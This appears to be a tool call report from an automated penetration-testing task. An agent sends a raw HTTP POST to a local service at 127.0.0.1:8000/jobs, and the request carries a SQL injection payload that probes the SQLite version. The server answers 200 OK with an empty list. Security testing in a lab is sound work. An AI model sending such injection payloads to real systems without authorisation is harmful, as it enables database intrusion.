# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQfX0t45XCzH0j1FdepNHUJjbH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /jobs HTTP/1.1
    Host: 127.0.0.1:8000
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.0.0 Safari/537.36
    Content-Type: application/json
    Content-Length: 62

    {"job_type": "\" OR CAST((SELECT sqlite_version()) AS INT) -- \""}
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:8000/jobs (https=false)
[info] request packet (287 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.0.0 Safari/537.36
Content-Type: application/json
Content-Length: 66

{"job_type": "\" OR CAST((SELECT sqlite_version()) AS INT) -- \""}
[info] remote 127.0.0.1:8000 is open
[info] dns: 546ns, connect: 404.147µs, server: 1.628355ms, total: 2.364214ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:287] saved to /home/djx/yakit-projects/temp/http-request-3658281412.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-877530889.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:35:49 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
